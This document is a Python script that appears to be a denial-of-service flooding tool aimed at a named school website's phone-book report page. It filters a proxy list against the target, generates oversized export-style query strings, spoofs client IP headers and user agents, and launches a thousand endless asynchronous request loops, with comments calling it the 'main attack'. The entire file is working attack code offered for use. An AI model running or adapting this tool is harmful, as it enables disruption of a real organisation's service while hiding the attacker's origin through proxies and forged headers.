import asyncio
import aiohttp
import random
import time
import simple_colors
import string
import threading
from queue import Queue

Banner = r"""        ,----,                                                              
      ,/   .`|                                                              
    ,`   .'  :  ,---,                                                       
  ;    ;     /,--.' |                                                       
.'___,/    ,' |  |  :                                                       
|    :     |  :  :  :                                                       
;    |.';  ;  :  |  |,--.   ,---.                                           
`----'  |  |  |  :  '   |  /     \                                          
    '   :  ;  |  |   /' : /    /  |                                         
    |   |  '  '  :  | | |.    ' / |                                         
    '   :  |  |  |  ' | :'   ;   /|                                         
    ;   |.'   |  :  :_:,''   |  / |     ,-.                                 
    '---'     |  | ,'    |   :    | ,--/ /|                                 
         .---.`--''       \   \  /,--. :/ |                                 
        /. ./|             `----' :  : ' /                                  
     .-'-. ' |   ,---.     ,---.  |  '  /                                   
    /___/ \: |  /     \   /     \ '  |  :                                   
 .-'.. '   ' . /    /  | /    /  ||  |   \                                  
/___/ \:     '.    ' / |.    ' / |'  : |. \                                 
.   \  ' .\   '   ;   /|'   ;   /||  | ' \ \                                
 \   \   ' \ |'   |  / |'   |  / |'  : |--'                                 
  \   \  |--" |   :    ||   :    |;  |,'                                    
   \   \ |     \   \  /  \   \  / '--'                                      
    '---"       `----'    `----'   ___                                      
      ,---,                      ,--.'|_    ,--,                            
    ,---.'|                      |  | :,' ,--.'|         ,---,              
    |   | :            .--.--.   :  : ' : |  |,      ,-+-. /  |             
    |   | |   ,---.   /  /    '.;__,'  /  `--'_     ,--.'|'   |  ,--.--.    
  ,--.__| |  /     \ |  :  /`./|  |   |   ,' ,'|   |   |  ,"' | /       \   
 /   ,'   | /    /  ||  :  ;_  :__,'| :   '  | |   |   | /  | |.--.  .-. |  
.   '  /  |.    ' / | \  \    `. '  : |__ |  | :   |   | |  | | \__\/: . .  
'   ; |:  |'   ;   /|  `----.   \|  | '.'|'  : |__ |   | |  |/  ," .--.; |  
|   | '/  ''   |  / | /  /`--'  /;  :    ;|  | '.'||   | |--'  /  /  ,.  |  
|   :    :||   :    |'--'.     / |  ,   / ;  :    ;|   |/     ;  :   .'   \ 
 \   \  /   \   \  /   `--'---'   ---`-'  |  ,   / '---'      |  ,     .-./ 
  `-==='     `----'                        ---`-'              `--`---'     
  ,--.'|_    ,--,                                                           
  |  | :,' ,--.'|    ,---.        ,---,                                     
  :  : ' : |  |,    '   ,'\   ,-+-. /  |                                    
.;__,'  /  `--'_   /   /   | ,--.'|'   |                                    
|  |   |   ,' ,'| .   ; ,. :|   |  ,"' |                                    
:__,'| :   '  | | '   | |: :|   | /  | |                                    
  '  : |__ |  | : '   | .; :|   | |  | |                                    
  |  | '.'|'  : |_|   :    ||   | |  |/                                     
  ;  :    ;|  | '.'\   \  / |   | |--'                                      
  |  ,   / ;  :    ;`----'  |   |/                                          
   ---`-'  |  ,   /         '---'                                           
            ---`-'                                                          
"""
print("A little upgrade from the last one....")
print(simple_colors.yellow("|Warning|Auto start Version with persistance Beta 1....."))
print(simple_colors.red(Banner))

# ========== PROXY FILTER ==========
TARGET_TEST_URL = "https://dec.kidsnewflowerschool.com/report-center-print-phone-book"
PROXY_TIMEOUT = 10
FILTER_THREADS = 100

class ProxyFilter:
    def __init__(self):
        self.working_proxies = []
        self.proxy_queue = Queue()
        self.lock = threading.Lock()
    
    def load_raw_proxies(self, filename="Wproxies.txt"):
        try:
            with open(filename, "r") as f:
                proxies = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            return proxies
        except FileNotFoundError:
            print(simple_colors.red(f"[!] {filename} not found!"))
            return []
    
    def test_proxy_worker(self):
        while not self.proxy_queue.empty():
            proxy = self.proxy_queue.get()
            proxy_url = f"http://{proxy}"
            
            try:
                response = requests.get(
                    TARGET_TEST_URL,
                    proxies={"http": proxy_url, "https": proxy_url},
                    timeout=PROXY_TIMEOUT,
                    headers={"User-Agent": "Mozilla/5.0"}
                )
                
                if response.status_code in [200, 403, 405, 404, 500, 502, 503]:
                    with self.lock:
                        self.working_proxies.append(proxy)
                        print(simple_colors.green(f"[✓] Working: {proxy} - Status: {response.status_code}"))
                else:
                    print(simple_colors.red(f"[✗] Bad: {proxy} - Status: {response.status_code}"))
            except Exception as e:
                print(simple_colors.red(f"[✗] Dead: {proxy}"))
            
            self.proxy_queue.task_done()
    
    def filter_proxies(self):
        raw_proxies = self.load_raw_proxies()
        if not raw_proxies:
            return []
        
        print(simple_colors.cyan(f"[*] Testing {len(raw_proxies)} proxies against target URL..."))
        
        for proxy in raw_proxies:
            self.proxy_queue.put(proxy)
        
        threads = []
        for _ in range(min(FILTER_THREADS, len(raw_proxies))):
            t = threading.Thread(target=self.test_proxy_worker)
            t.daemon = True
            t.start()
            threads.append(t)
        
        self.proxy_queue.join()
        
        # Save filtered proxies
        with open("filtered_proxies.txt", "w") as f:
            for proxy in self.working_proxies:
                f.write(f"{proxy}\n")
        
        print(simple_colors.green(f"[+] Filtered proxies: {len(self.working_proxies)} working"))
        return self.working_proxies

# Run proxy filter before starting main attack
proxy_filter = ProxyFilter()
working_proxies_list = proxy_filter.filter_proxies()

class ProxyManager:
    def __init__(self):
        self.proxy_pool = []
        self.size = 0
        self.index = 0

    def load_filtered_proxies(self):
        self.proxy_pool = [f"http://{p}" for p in working_proxies_list]
        self.size = len(self.proxy_pool)
        print(simple_colors.cyan(f"[*] Loaded {self.size} filtered proxies"))

    def get_next_proxy(self):
        if self.size == 0:
            return None
        proxy = self.proxy_pool[self.index]
        self.index = (self.index + 1) % self.size
        return proxy

proxy_manager = ProxyManager()
proxy_manager.load_filtered_proxies()

def generate_long_random_string(min_len=50, max_len=200):
    length = random.randint(min_len, max_len)
    chars = string.ascii_letters + string.digits + "_-."
    return ''.join(random.choices(chars, k=length))

def generate_massive_random_string(min_len=200, max_len=1000):
    length = random.randint(min_len, max_len)
    chars = string.ascii_letters + string.digits + "_-.,;!@#$%^&*()[]{}|:<>?=+"
    return ''.join(random.choices(chars, k=length))

def generate_url_with_random_suffix():
    base_url = "https://dec.kidsnewflowerschool.com/report-center-print-phone-book"
    
    params = [
        ("export", "pdf"),
        ("include", "all"),
        ("limit", "999999"),
        ("export", "csv"),
        ("delimiter", "comma"),
        ("encoding", "utf8"),
        ("include_headers", generate_long_random_string(100, 500)),
        ("download", "true"),
        ("compress", "false"),
        ("include_relations", "true"),
        ("filter", "active"),
        ("sort", "name"),
        ("order", "asc"),
        ("page", "all"),
        ("format", "xlsx"),
        ("detailed", "true"),
        ("size", "10000"),
        ("export", "detailed_pdf"),
        ("include_all", "true"),
        ("records", "999999"),
        ("action", "generate"),
        ("report_type", "complete"),
        ("output", "pdf"),
        ("download", "full_database"),
        ("tables", "users,contacts,phones"),
        ("search", "*"),
        ("filter", "active=true"),
        ("sort_by", "name,phone,email"),
        ("report", "consolidated"),
        ("years", "2010-2024"),
        ("terms", "all"),
        ("format", "json"),
        ("pretty", "true"),
        ("depth", "10"),
        ("relations", "all"),
        ("action", "print_all"),
        ("paper_size", "A3"),
        ("orientation", "landscape"),
        ("export", "archive"),
        ("compress", "zip"),
        ("password_protected", "true"),
        ("generate", "directory"),
        ("include", "photos,addresses,emergency"),
        ("data", "complete"),
        ("with_trashed", "true"),
        ("deleted_records", "true"),
        ("report", "statistical"),
        ("calculations", "avg,sum,count,min,max"),
        ("export", "multi_format"),
        ("pdf", "true"),
        ("excel", "true"),
        ("csv", "true"),
        ("filter_by", "all_active_users"),
        ("status", "active,enrolled,registered"),
        ("include_attachments", "true"),
        ("documents", "true"),
        ("signatures", "true"),
        ("report", "comprehensive"),
        ("sections", "all"),
        ("appendices", "true"),
        ("data_export", "complete"),
        ("format", "sql"),
        ("include_schema", "true"),
        ("action", "batch_print"),
        ("batch_size", "1000"),
        ("concurrent", "true"),
        ("export", "formatted"),
        ("headers", "true"),
        ("footers", "true"),
        ("watermark", "true"),
        ("report", "analytical"),
        ("metrics", "count,sum,average,percentage"),
        ("include_related", "parents,guardians,siblings,emergency_contacts"),
        ("generate", "mailing_labels"),
        ("format", "sheet"),
        ("per_page", "30"),
        ("data", "raw"),
        ("unformatted", "true"),
        ("include_ids", "true"),
        ("timestamps", "true"),
        ("export", "backup"),
        ("tables", "all"),
        ("relations", "true"),
        ("constraints", "true"),
        ("report", "consolidated_phonebook"),
        ("divisions", "all"),
        ("departments", "all"),
        ("action", "export_all"),
        ("batch", "true"),
        ("async", "false"),
        ("wait_for_completion", "true"),
        ("format", "custom"),
        ("template", "detailed"),
        ("fields", "all"),
        ("extended_info", "true"),
        ("export", "print_ready"),
        ("bleed", "true"),
        ("crop_marks", "true"),
        ("registration_marks", "true"),
        ("include_aggregates", "true"),
        ("totals", "true"),
        ("subtotals", "true"),
        ("grand_total", "true"),
        ("report", "directory"),
        ("sort_order", "last_name,first_name,grade,section"),
        ("data", "unified"),
        ("merge_duplicates", "false"),
        ("validate", "true"),
        ("verify", "true"),
        ("export", "structured"),
        ("hierarchy", "true"),
        ("tree_view", "true"),
        ("expand_all", "true"),
        ("action", "generate_report"),
        ("parameters", "all"),
        ("filters", "none"),
        ("restrictions", "none"),
        ("format", "tabular"),
        ("columns", "all"),
        ("rows", "all"),
        ("wrap_text", "true"),
        ("auto_size", "true"),
        ("include_metadata", "true"),
        ("created_by", "true"),
        ("created_at", "true"),
        ("updated_by", "true"),
        ("report", "master_list"),
        ("statuses", "all"),
        ("categories", "all"),
        ("types", "all"),
        ("export", "complete_package"),
        ("compress", "tar.gz"),
        ("split_size", "1GB"),
        ("parts", "10"),
        ("search", "full_text"),
        ("operator", "OR"),
        ("mode", "fuzzy"),
        ("threshold", "0.1"),
        ("wildcards", "true"),
        ("data", "enriched"),
        ("augment", "true"),
        ("enhance", "true"),
        ("normalize", "true"),
        ("report", "operational"),
        ("include_logs", "true"),
        ("include_audit", "true"),
        ("include_changes", "true"),
        ("format", "printable"),
        ("margins", "small"),
        ("font_size", "8"),
        ("line_spacing", "1.0"),
        ("export", "dataset"),
        ("train_test_split", "false"),
        ("shuffle", "false"),
        ("seed", "12345"),
        ("action", "process"),
        ("algorithm", "complex"),
        ("iterations", "100"),
        ("precision", "high"),
        ("include_computed", "true"),
        ("derived_fields", "true"),
        ("calculated_columns", "true"),
        ("report", "synoptic"),
        ("perspective", "360"),
        ("dimensions", "all"),
        ("measures", "all"),
        ("data", "exhaustive"),
        ("leave_nothing_out", "true"),
        ("omit_nothing", "true"),
        ("with_images", "true"),
        ("compression", "none"),
        ("quality", "maximum"),
        ("include_formulas", "true"),
        ("macros", "true"),
        ("pivot_tables", "true"),
        ("encryption", "aes256"),
        ("key_size", "4096"),
        ("salt_rounds", "10000"),
        ("join_tables", "true"),
        ("multiple_joins", "true"),
        ("subqueries", "true"),
        ("high_resolution", "true"),
        ("dpi", "600"),
        ("color_space", "cmyk"),
        ("duplex", "true"),
        ("copies", "10"),
        ("collate", "true"),
        ("staple", "true"),
        ("watermark", "true"),
        ("security_features", "true"),
        ("digital_signature", "true"),
        ("all_years", "true"),
        ("all_terms", "true"),
        ("all_sections", "true"),
        ("expand_all", "true"),
        ("show_details", "true"),
        ("verbose", "true"),
        ("maximum_records", "true"),
        ("no_limit", "true"),
        ("pagination", "all"),
        ("full_export", "true"),
        ("complete_backup", "true"),
        ("everything", "true"),
        ("session_token", generate_massive_random_string(500, 2000)),
        ("cache_buster", generate_long_random_string(100, 300)),
        ("request_id", generate_long_random_string(50, 150)),
        ("correlation_id", generate_long_random_string(60, 180)),
        ("trace_id", generate_long_random_string(70, 200)),
        ("debug_token", generate_massive_random_string(300, 1000)),
        ("analytics_id", generate_long_random_string(80, 250)),
        ("client_session", generate_massive_random_string(400, 1500)),
        ("user_context", generate_long_random_string(120, 350)),
        ("auth_token", generate_massive_random_string(600, 2500)),
        ("validation_key", generate_long_random_string(90, 280)),
        ("security_token", generate_massive_random_string(500, 2000)),
        ("anti_forgery_token", generate_long_random_string(110, 320)),
        ("csrf_token", generate_long_random_string(80, 240)),
        ("jwt_token", generate_massive_random_string(700, 3000)),
        ("oauth_token", generate_long_random_string(130, 380)),
        ("api_key", generate_long_random_string(95, 290)),
        ("secret_hash", generate_massive_random_string(800, 3500)),
        ("encryption_key", generate_long_random_string(140, 400)),
        ("digital_signature", generate_massive_random_string(900, 4000)),
        ("certificate_hash", generate_long_random_string(160, 450)),
        ("session_data", generate_massive_random_string(1000, 5000)),
        ("user_data", generate_long_random_string(180, 500)),
        ("metadata", generate_massive_random_string(1200, 6000)),
        ("payload", generate_massive_random_string(1500, 7000)),
        ("content_hash", generate_long_random_string(200, 550)),
        ("integrity_check", generate_long_random_string(170, 480)),
        ("checksum", generate_long_random_string(85, 260)),
        ("signature", generate_massive_random_string(2000, 10000)),
    ]
    
    selected_params = random.sample(params, random.randint(5, 20))
    
    param_strings = []
    for key, value in selected_params:
        if random.random() < 0.3:
            value = generate_massive_random_string(100, 1000)
        elif random.random() < 0.5:
            value = generate_long_random_string(50, 300)
        param_strings.append(f"{key}={value}")
    
    if random.random() < 0.5:
        param_strings.append(f"random={generate_massive_random_string(200, 1500)}")
    
    random.shuffle(param_strings)
    
    if random.random() < 0.3:
        url = f"{base_url}#.contextapp?{'&'.join(param_strings)}"
    else:
        url = f"{base_url}?{'&'.join(param_strings)}"
    
    return base_url

Initlization_payloadsXUrls = []
for _ in range(100):
    Initlization_payloadsXUrls.append(generate_url_with_random_suffix())

urls_post = ["https://example.com", "https://example.com"]

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.5 Safari/605.1.15"
]

params_list = [
    {"q": "test", "page": "1"},
    {"q": "demo", "page": "2"},
    {"q": "async", "page": "3"}
]

payloads = [
    {"username": "test1", "action": "ping"},
    {"username": "demo2", "action": "check"},
    {"username": "user3", "action": "submit"}
]

def random_ip():
    return ".".join(str(random.randint(0, 255)) for _ in range(4))

def random_header():
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.5 Safari/605.1.15"
    ]

    cookies = [
        "XSRF-TOKEN=exampletoken; textme_session=examplesession",
        "XSRF-TOKEN=randomtoken; textme_session=randomsession"
    ]

    hosts = [
        "dec.kidsnewflowerschool.com"
    ]

    def random_ip():
        return ".".join(str(random.randint(1, 254)) for _ in range(4))

    ip = random_ip()
    ua = random.choice(user_agents)
    cookie = random.choice(cookies)
    host = random.choice(hosts)
    headers = {
        "Host": host,
        "User-Agent": ua,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Cookie": cookie,
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-User": "?1",
        "Sec-Fetch-Dest": "document",
        "Sec-CH-UA": '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
        "Sec-CH-UA-Mobile": "?0",
        "Sec-CH-UA-Platform": '"Windows"',
        "X-Forwarded-For": ip,
        "X-Real-IP": ip,
        "Priority": "u=0,i"
    }

    return headers

async def worker_get(session):
    global Operation_persistance_index
    Operation_persistance_index = 0
    while True:
        url = random.choice(Initlization_payloadsXUrls)
        headers = random_header()
        params = random.choice(params_list)
        proxy = proxy_manager.get_next_proxy()
        Operation_persistance_index += 1
        print(simple_colors.blue(f"Current operation Index: {Operation_persistance_index}"))
        try:
            async with session.get(url, headers=headers, params=params, proxy=proxy, timeout=30) as r:
                response_text = await r.text()
                if str(r.status) == "405":
                    print(simple_colors.green("405, Payload accepted"))
                    print(simple_colors.cyan(f"Response: {response_text[:200]}"))  # Print first 200 chars
                else:
                    print(simple_colors.blue(">>") + simple_colors.red(f"{r.status}"))
                    print(simple_colors.yellow(f"Response: {response_text[:200]}"))  # Print first 200 chars
        except aiohttp.ClientResponseError as e:
            print(simple_colors.red(f"Connection Convection ___{e}"))
            if hasattr(e, 'message'):
                print(simple_colors.yellow(f"Error response: {e.message[:200]}"))
        except aiohttp.ClientConnectorError as e:
            print(simple_colors.red(f"Connection Convection 2 -{e}"))
        except asyncio.TimeoutError as e:
            print(simple_colors.yellow("Potential Payload Acception||") + simple_colors.red(f"Connection Connvection 3 -{e}"))
        except Exception as e:
            print(simple_colors.red(f"Connvection Connvection 4 -{e}"))
            print(simple_colors.yellow(f"Exception details: {str(e)[:200]}"))
        if Operation_persistance_index == 1000:
            Operation_persistance_index = 0
            time.sleep(0.01)

async def main():
    connector = aiohttp.TCPConnector(limit=0, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = []
        for _ in range(1000):
            tasks.append(asyncio.create_task(worker_get(session)))
        await asyncio.gather(*tasks)

if __name__ == "__main__":
    import requests  # Import for filter
    asyncio.run(main())
